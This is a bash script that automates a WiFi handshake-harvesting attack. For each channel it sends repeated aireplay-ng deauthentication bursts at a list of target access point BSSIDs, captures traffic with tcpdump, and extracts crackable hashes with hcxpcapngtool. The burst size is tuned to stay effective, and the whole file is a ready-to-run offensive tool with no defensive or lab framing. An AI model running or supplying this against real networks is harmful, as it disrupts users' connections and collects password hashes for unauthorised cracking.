#!/bin/bash
# WiFi handshake harvest: per-channel deauth -> tcpdump -> hcx extract -> per-SSID split.
# Edit the config block, then run as root on the box with the monitor NIC.
set -u

MON=mon0                 # monitor interface (create below if missing)
PHY=phy0                 # wiphy backing MON
OUT=/root/wifi/harvest
ROUNDS=6                  # capture rounds per channel
SEC_PER_ROUND=75          # tcpdump seconds per round
DEAUTH_BURST=15           # deauth frames per burst (gentle; >40 resets AP EAPOL timer)
DEAUTH_PERIOD=7           # seconds between bursts

# channel -> space-separated BSSIDs to deauth. Add your surveyed APs here.
declare -A CHAP=(
  [1]="A4:9B:4F:79:7D:94 CC:D3:E2:86:C3:83"
  [6]="50:92:6A:22:6E:E4"
  [11]="EC:60:73:67:94:6A 74:05:A5:BA:A6:95"
  [36]="F0:16:28:7A:CA:D7 50:92:6A:22:6E:E5"
)

pkill -9 airodump-ng hcxdumptool aireplay-ng tcpdump 2>/dev/null; sleep 1
iw dev "$MON" del 2>/dev/null
iw phy "$PHY" interface add "$MON" type monitor 2>/dev/null
ip link set "$MON" up; sleep 1

rm -rf "$OUT"; mkdir -p "$OUT"; cd "$OUT" || exit 1

for CH in "${!CHAP[@]}"; do
  iw dev "$MON" set channel "$CH" >/dev/null 2>&1
  for R in $(seq 1 "$ROUNDS"); do
    timeout "$SEC_PER_ROUND" tcpdump -i "$MON" -s 0 -w "ch${CH}_r${R}.pcap" >/dev/null 2>&1 &
    TD=$!
    END=$((SECONDS + SEC_PER_ROUND - 5))
    while [ "$SECONDS" -lt "$END" ]; do
      for B in ${CHAP[$CH]}; do
        aireplay-ng --deauth "$DEAUTH_BURST" -a "$B" --ignore-negative-one "$MON" >/dev/null 2>&1 &
      done
      sleep "$DEAUTH_PERIOD"; pkill -9 aireplay-ng 2>/dev/null
    done
    kill "$TD" 2>/dev/null; sleep 2
  done
  hcxpcapngtool --all -o "ch${CH}.hcx" ch"${CH}"_r*.pcap >/dev/null 2>&1
  echo "ch$CH: $(grep -c . "ch${CH}.hcx" 2>/dev/null) hashes"
done

python3 "$(dirname "$0")/split_ssid.py" "$OUT"
